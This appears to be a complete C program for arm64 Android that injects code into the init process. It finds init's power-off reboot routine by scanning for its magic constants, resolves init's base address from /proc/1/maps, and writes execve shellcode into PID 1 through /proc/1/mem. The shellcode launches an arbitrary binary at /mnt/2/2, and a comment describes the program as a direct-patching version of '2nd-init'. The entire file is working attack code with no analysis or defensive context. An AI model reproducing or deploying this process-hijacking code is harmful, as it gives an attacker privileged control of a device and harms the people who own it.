#include <fcntl.h>
#include <inttypes.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <syscall.h>
#include <unistd.h>

static uint64_t FindRebootSystem() {
  FILE* f = fopen("/system/bin/init", "r");
  fseek(f, 0, SEEK_END);
  off_t length = ftell(f);
  fseek(f, 0, SEEK_SET);
  void* buf = malloc(length);
  fread(buf, 1, length, f);
  fclose(f);

  uint32_t mov_rb_power_off[] = {
      // https://cs.android.com/android/platform/superproject/main/+/main:system/core/init/reboot_utils.cpp;l=114;drc=61197364367c9e404c7da6900658f1b16c42d0da
      0x529fdb80,  // mov     w0, #0xfedc             // =65244
      0x72a86420,  // movk    w0, #0x4321, lsl #16
  };

  uint32_t* function_start =
      memmem(buf, length, mov_rb_power_off, sizeof(mov_rb_power_off));
  // sub     sp, sp, #0x60
  while (*function_start != 0xd10183ff) {
    function_start--;
  }
  free(buf);
  return (void*)function_start - buf;
}

static uint64_t FindInitBase(void) {
  FILE* maps_file = fopen("/proc/1/maps", "r");
  // https://cs.android.com/android/platform/superproject/main/+/main:frameworks/libs/binary_translation/base/maps_snapshot.cc
  char line[512], pathname[256];
  uintptr_t start, end;
  while (fgets(line, sizeof(line), maps_file)) {
    // Maximum string size 255 so that we have space for the terminating '\0'.
    int match_count = sscanf(
        line, "%" SCNxPTR "-%" SCNxPTR " %*s %*lx %*x:%*x %*lu%*[ ]%255s",
        &start, &end, pathname);
    if (match_count == 3 && !strcmp("/system/bin/init", pathname)) {
      break;
    }
  }
  fclose(maps_file);
  return start;
}

void shellcode(void) {
  asm volatile(
      ".global shellcode_start\n"
      "shellcode_start:\n"
      "mov x8, #221\n" /* __NR_execve */
      "adr x0, my_executable_path\n"
      "mov x1, xzr\n"
      "mov x2, xzr\n"
      "svc #0\n"
      "b .\n"
      "my_executable_path:\n"
      ".asciz \"/mnt/2/2\"\n"
      ".global shellcode_end\n"
      "shellcode_end:");
  __builtin_unreachable();
}

extern char shellcode_start;
extern char shellcode_end;

static void PatchInit(uint64_t function_start, uint64_t init_base) {
  fprintf(stderr, "function_start %lx init_base %lx\n", function_start,
          init_base);
  int fd = open("/proc/1/mem", O_RDWR | O_CLOEXEC);
  if (fd == -1) {
    abort();
  }
  uint64_t size = &shellcode_end - &shellcode_start;
  if (pwrite(fd, &shellcode_start, size, init_base + function_start) != size) {
    abort();
  }
  close(fd);
}

int main() {
  // the original 2nd-init used ptrace, but we can just patch init directly
  uint64_t function_start = FindRebootSystem();
  uint64_t init_base = FindInitBase();
  PatchInit(function_start, init_base);
}
